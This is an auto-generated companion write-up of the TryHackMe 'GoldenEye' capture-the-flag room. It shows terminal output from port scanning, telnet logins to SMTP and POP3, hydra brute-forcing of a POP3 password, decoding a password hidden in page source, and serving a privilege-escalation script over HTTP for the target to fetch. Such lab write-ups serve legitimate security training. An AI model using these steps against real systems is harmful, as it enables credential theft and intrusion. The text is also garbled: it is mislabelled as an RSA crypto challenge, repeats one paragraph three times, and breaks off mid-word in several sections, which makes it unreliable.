# GoldenEye

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DB0742942ECF5A71`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: GoldenEye.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/GoldenEye.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** Unknown
**Difficulty:** 

## Description

Start Machine This room will be a guided challenge to hack the James Bond styled box and get root. Credit to creosote for creating this VM. This machine is used here with the explicit permission of the creator <3 So.. Lets get started! Answer the questions below First things first, connect to our network and deploy the machine. Question Done Use nmap to scan the network for all ports. How many ports are open? nmap -p- -Pn 4* Take a look on the website, take a dive into the source code too and remember to inspect all scripts! Question Done Who needs to make sure they update their default password? Boris* Whats their password? InvincibleHack3r* Now go use those credentials and login to a part

## Concept

Start Machine This room will be a guided challenge to hack the James Bond styled box and get root. Credit to creosote for creating this VM. This machine is used here with the explicit permission of the creator <3 So.. Lets get started! Answer the questions below First things first, connect to our network and deploy the machine. Question Done Use nmap to scan the network for all ports. How many ports are open? nmap -p- -Pn 4* Take a look on the website, take a dive into the source code too and remember to inspect all scripts! Question Done Who needs to make sure they update their default password? Boris* Whats their password? InvincibleHack3r* Now go use those credentials and login to a part

## Objective

Reproduce the documented solution for GoldenEye and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Intro & Enumeration
- Its mail time...
- GoldenEye Operators Training
- Privilege Escalation

## Tools

nmap, curl, wget, netcat, python, strings, file, exiftool, tcpdump, hydra, openssl, cyberchef, ltrace, strace, dig

## Phases

### enumeration: Intro & Enumeration

Start Machine This room will be a guided challenge to hack the James Bond styled box and get root. Credit to creosote for creating this VM. This machine is used here with the explicit permission of the creator <3 So.. Lets get started! Answer the questions below First things first, connect to our network and deploy the machine. Question Done Use nmap to scan the network for all ports. How many ports are open? nmap -p- -Pn 4* Take a look on the website, take a dive into the source code too and re

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A -Pn
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Nmap? More like slowmap.🐢

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:25
Open {target_ip}:80
Open {target_ip}:55006
Open {target_ip}:55007
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

Host discovery disabled (-Pn). All addresses will be m

### analysis: Its mail time...

Onto the next steps.. Answer the questions below Take a look at some of the other services you found using your nmap scan. Are the credentials you have re-usable? Question Done If those creds don't seem to work, can you use another program to find other users and passwords? Maybe Hydra?Whats their new password? pop3 secret1!* Inspect port 55007, what services is configured to use this port? telnet* Login using that service and the credentials you found earlier. Question Done What can you find on

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ telnet {target_ip} 25
Trying {target_ip}...
Connected to {target_ip}.
Escape character is '^]'.
220 ubuntu GoldentEye SMTP Electronic-Mail agent
HELO telnet
250 ubuntu
USER boris
502 5.5.2 Error: command not recognized
QUIT
221 2.0.0 Bye
Connection closed by foreign host.

┌──(kali㉿kali)-[~/Downloads]
└─$ telnet {target_ip} 55007
Trying {target_ip}...
Connected to {target_ip}.
Escape character is '^]'.
+OK GoldenEye POP3 Electronic-Mail System
USER boris
+OK
PASS InvincibleHack3r
-ERR [AUTH] Authentication failed.
-ERR Disconnected for inactivity.
Connection closed by foreign host.

BTW Natalya says she can break your codes

┌──(kali㉿kali)-[~/Downloads]
└─$ hydra -l boris -P /usr/share/wordlists/fasttrack.txt pop3://{target_ip}:55007 -t 64
Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

H

### analysis: GoldenEye Operators Training

Enumeration really is key. Making notes and referring back to them can be lifesaving. We shall now go onto getting a user shell. Answer the questions below If you remembered in some of the emails you discovered, there is the severnaya-station.com website. To get this working, you need up update your DNS records to reveal it. If you're on Linux edit your "/etc/hosts" file and add: severnaya-station.com If you're on Windows do the same but in the "c:\Windows\System32\Drivers\etc\hosts" file Comple

**Expected:** └─$ tail /etc/hosts           
{target_ip} team.thm
{target_ip} dev.team.thm
{target_ip} set.windcorp.thm
{target_ip} Osiris.windcorp.thm Osiris osiris.windcorp.thm
{target_ip}  UNATCO
{target_ip} jack.thm
#127.0.0.1  newcms.mofo.pwn
{target_ip} holo.live 
{target_ip} www.holo.live admin.holo.live dev.holo.live
{target_ip}  severnaya-station.com

view-source:http://severnaya-station.com/terminal.js

var data = [
  {
    GoldenEyeText: "Severnaya Auxiliary Control Station****TOP SECRET ACCESS****Accessing Server IdentityServer Name:....................GOLDENEYEUser: UNKNOWNNaviagate to /sev-home/ to login"
  }
];

//
//Boris, make sure you update your default password. 
//My sources say MI6 maybe planning to infiltrate. 
//Be on the lookout for any suspicious network traffic....
//
//I encoded you p@ssword below...
//
//&#73;&#110;&#118;&#105;&#110;&#99;&#105;&#98;&#108;&#101;&#72;&#97;&#99;&#107;&#51;&#114;
//
//BTW

### privilege_escalation: Privilege Escalation

Now that you have enumerated enough to get an administrative moodle login and gain a reverse shell, its time to priv esc. Answer the questions below Download the linuxprivchecker to enumerate installed development tools. To get the file onto the machine, you will need to wget your local machine as the VM will not be able to wget files on the internet. Follow the steps to get a file onto your VM: Download the linuxprivchecker file locally Navigate to the file on your file system Do: python -m Sim

**Expected:** ┌──(kali㉿kali)-[~/Downloads]
└─$ nano linuxprivchecker.py 
                                                                                
┌──(kali㉿kali)-[~/Downloads]
└─$ python3 -m http.server 8000
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
{target_ip} - - [03/Feb/2023 14:29:44] "GET /linuxprivchecker.py HTTP/1.1" 200 

] 25,304       122KB/s   in 0.2s   

2023-02-03 11:29:45 (122 KB/s) - 'linuxprivchecker.py' saved [25304/25304]

www-data@ubuntu:/tmp$ chmod +x linuxprivchecker.py

www-data@ubuntu:/tmp$ pytho

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `GoldenEye.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/GoldenEye.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
